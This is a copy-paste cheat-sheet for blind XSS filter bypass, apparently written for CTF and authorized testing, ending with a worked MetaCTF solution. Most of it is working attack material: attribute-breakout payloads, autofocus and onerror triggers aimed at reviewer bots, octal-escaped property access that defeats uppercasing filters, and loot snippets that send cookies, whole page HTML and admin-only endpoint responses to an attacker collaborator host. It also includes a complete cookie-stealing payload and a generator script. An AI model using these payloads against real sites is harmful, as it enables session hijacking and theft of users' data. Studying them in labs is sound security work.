# Filter-bypass cheat-sheet (blind XSS exfil)

Copy-paste snippets and the reasoning behind each. All for authorized testing / CTF.
These mirror what `scripts/xss_exfil.py` generates; use them when you need to hand-tune.

## Table of contents
1. Context → breakout
2. The no-interaction trigger
3. Defeating an uppercasing filter (octal + named global)
4. Quote collisions and `&quot;` decoding
5. Loot expressions (cookie / DOM / fetch chain)
6. Worked example: ACMEcorp (MetaCTF)

---

## 1. Context → breakout

Find your reflected marker in the reviewer's raw HTML and match the context:

| Sink context         | Breakout | Payload shape                                             |
|----------------------|----------|----------------------------------------------------------|
| `value='MARKER'`     | `'`      | `' ID=XYZ AUTOFOCUS ONFOCUS='<js>' X='`                  |
| `value="MARKER"`     | `"`      | `" ID=XYZ AUTOFOCUS ONFOCUS="<js>" X="`                  |
| raw HTML between tags| none     | `<IMG ID=XYZ SRC=X ONERROR="<js>">` or `<INPUT ID=XYZ AUTOFOCUS ONFOCUS="<js>">` |

**Why "add attributes" instead of "close the tag and open a new one":** injecting
`ID=... AUTOFOCUS ONFOCUS=...` into the *existing* `<input>` keeps the markup valid
and avoids relying on the browser's error recovery. The trailing `X='` (or `X="`)
re-opens a quote so the element's original closing quote is absorbed as a dummy
attribute value.

If BOTH quotes are escaped you can't break out of a quoted attribute at all — look for
a different sink, an unquoted attribute, or a raw-HTML context instead.

---

## 2. The no-interaction trigger

A headless reviewer bot never clicks or hovers, so the handler must self-fire:

- `AUTOFOCUS ONFOCUS=...` on a focusable element (input/textarea/button) — fires on load.
- `<IMG SRC=X ONERROR=...>` — fires when the bogus image fails to load.
- `<SVG ONLOAD=...>` — fires on load (raw-HTML context).
- `<BODY ONPAGESHOW=...>` / `ONload` — if you control enough of the document.

Prefer autofocus/onfocus when the sink is already an input; it's the least likely to be
stripped and needs no extra network fetch.

---

## 3. Defeating an uppercasing filter (`strtoupper`, `toupper`, CSS `text-transform` is NOT this)

The server upper-cases your bytes before storing/reflecting them. JS identifiers and
property names are case-sensitive, so `document`, `window`, `location`, `cookie`,
`fetch`, `this` all become unusable (`DOCUMENT` is not a thing).

Two moves, used together:

**(a) Element handle via a named global.** An element with `id=XYZ` is exposed as
`window.XYZ`. `XYZ` is already all-caps, so it survives. Inside an inline handler, the
bare identifier `XYZ` resolves to that element — giving you a foothold without any
lowercase keyword. From the element you reach everything else:
`XYZ.ownerDocument` → the document, `.ownerDocument.defaultView` → the window.

**(b) Octal string escapes for every property name.** A JS string `"\NNN"` is an octal
escape: `\143\157\157\153\151\145` === `"cookie"`. The escape is only digits and
backslashes, which an uppercasing filter leaves alone, and the JS engine decodes it at
runtime. So property access becomes bracket notation with octal-escaped keys:

```
XYZ["\157\167\156\145\162\104\157\143\165\155\145\156\164"]   // XYZ.ownerDocument
   ["\144\145\146\141\165\154\164\126\151\145\167"]            // .defaultView  (window)
   ["\154\157\143\141\164\151\157\156"]                        // .location
```

Generate octal for any string:

```python
def octal(s):  # -> JS double-quoted literal, all-caps-safe
    return '"' + "".join("\\%03o" % ord(c) if c.isalpha() and c.isascii() else c
                         for c in s) + '"'
```

(Hex `\xNN` and unicode `\uNNNN` work too, but hex letters a–f would be uppercased to
A–F and break; octal is purely numeric, so it's the safe choice under this filter.)

---

## 4. Quote collisions and `&quot;` decoding

If the sink HTML-escapes `"` to `&quot;` but leaves `'`, that's PHP `htmlspecialchars`
default (**ENT_COMPAT**). You can still put `"` *inside* an attribute value: the HTML
parser decodes `&quot;` back to `"` before handing the handler to the JS engine — **as
long as the `"` isn't what delimits the handler.** Rule of thumb that always holds:

> The quote that delimits the event-handler attribute and the quote used for JS string
> literals must be **different**.

- Handler in `'...'` → JS strings in `"..."` (the `"` may arrive as `&quot;`; fine).
- Handler in `"..."` → JS strings in `'...'`.

`scripts/xss_exfil.py` picks these automatically per context.

---

## 5. Loot expressions

Build these from the `XYZ` handle so they work under the uppercasing filter too
(shown here un-escaped for readability; octal-escape the property names when needed):

```js
// cookie (often IS the flag on CTF admin-bot challenges)
NAV = XYZ.ownerDocument.defaultView;
NAV.location = "<collab>?" + NAV.encodeURIComponent(XYZ.ownerDocument.cookie);

// whole reviewer-only page (flag rendered on their page, not in a cookie)
NAV.location = "<collab>?" + NAV.encodeURIComponent(XYZ.ownerDocument.documentElement.outerHTML);

// fetch an admin-only endpoint and exfiltrate the response (no cookie needed —
// the bot's own session authorizes the request)
XYZ.ownerDocument.defaultView.fetch("/admin/secret")
  .then(r => r.text())
  .then(t => XYZ.ownerDocument.defaultView.location = "<collab>?" + encodeURIComponent(t));
```

Navigation-based exfil is simplest for a one-shot bot; an image/`fetch` beacon is better
if you want the page to stay put for multiple steals.

---

## 6. Worked example: ACMEcorp (MetaCTF)

- Sink: `status.php` rendered the submitted **subject** inside `value='...'`.
- Filters: every byte `strtoupper`'d; output through `htmlspecialchars` ENT_COMPAT
  (`<`,`>`,`"` escaped, `'` **not**).
- Trigger: an HR headless-Chrome bot visited `status.php?requestnumber=<RRN>` after you
  POSTed the RRN to `inquiry.php`.
- Payload (subject field):

```
' ID=XYZ AUTOFOCUS ONFOCUS='XYZ["\157\167\156\145\162\104\157\143\165\155\145\156\164"]["\144\145\146\141\165\154\164\126\151\145\167"]["\154\157\143\141\164\151\157\156"]="https://<collab>/c=?"+XYZ["\157\167\156\145\162\104\157\143\165\155\145\156\164"]["\144\145\146\141\165\154\164\126\151\145\167"]["\145\156\143\157\144\145\125\122\111\103\157\155\160\157\156\145\156\164"](XYZ["\157\167\156\145\162\104\157\143\165\155\145\156\164"]["\143\157\157\153\151\145"])' X='
```

- Result: the bot's cookie was the flag — `flag=MetaCTF{unl1mit3d_reimbursements_f0r_life}`.
- Reproduce payload: `python3 scripts/xss_exfil.py --collab 'https://<collab>/c=?' --context attr-single --filter upper --goal cookie`
